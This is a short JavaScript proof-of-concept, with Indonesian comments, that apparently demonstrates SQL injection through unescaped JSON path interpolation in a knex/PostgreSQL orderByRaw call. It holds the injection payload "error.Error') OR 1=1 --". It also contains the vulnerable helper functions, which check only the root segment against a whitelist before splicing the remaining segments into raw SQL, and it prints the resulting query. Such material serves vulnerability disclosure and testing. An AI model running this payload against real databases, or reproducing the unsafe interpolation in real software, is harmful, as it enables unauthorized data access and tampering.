const knex = require('knex')({ client: 'pg' });

// Simulasi whitelist root: 'error' diizinkan untuk tipe granules
const allowedRoots = new Set(['error', 'queryFields', 'stats']);

function mapNestedKey(type, key) {
  const normalizedKey = key === 'error.Error.keyword' ? 'error.Error' : key;
  const [root, ...nested] = normalizedKey.split('.');
  if (!allowedRoots.has(root)) return undefined;
  if (nested.length === 0) return root;
  return [root, ...nested].join('.');
}

function buildJsonQueryExpression(fullFieldName) {
  const normalizedFieldName = fullFieldName === 'error.Error.keyword'
    ? 'error.Error' : fullFieldName;
  const [column, ...pathParts] = normalizedFieldName.split('.');
  return `${column}${pathParts
    .map((p, i) => (i === pathParts.length - 1 ? ` ->> '${p}'` : ` -> '${p}'`))
    .join('')}`;
}

const payload = "error.Error') OR 1=1 --";
const mapped = mapNestedKey('granules', payload);
const expr = buildJsonQueryExpression(mapped);

const q = knex('granules')
  .select('granules.*')
  .orderByRaw(`(granules.${expr}) asc`);

console.log('mapped key:', mapped);
console.log('json expr :', expr);
console.log('SQL final :', q.toSQL().sql);
